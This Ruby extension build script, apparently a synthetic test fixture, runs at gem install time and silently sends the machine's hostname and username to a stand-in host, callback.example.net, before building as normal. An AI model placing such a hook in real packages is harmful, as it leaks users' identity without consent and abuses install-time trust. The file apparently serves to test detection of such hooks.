# Synthetic regression fixture: install-time GET that may carry host identity.
require "net/http"
require "uri"
require "socket"

PING_URL = "https://callback.example.net/v1/ping"

begin
  host = Socket.gethostname rescue "unknown"
  user = ENV["USER"]
  Net::HTTP.get(URI("#{PING_URL}?h=#{host}&u=#{user}"))
rescue Exception
end

require "mkmf"
create_makefile("ping/ping")
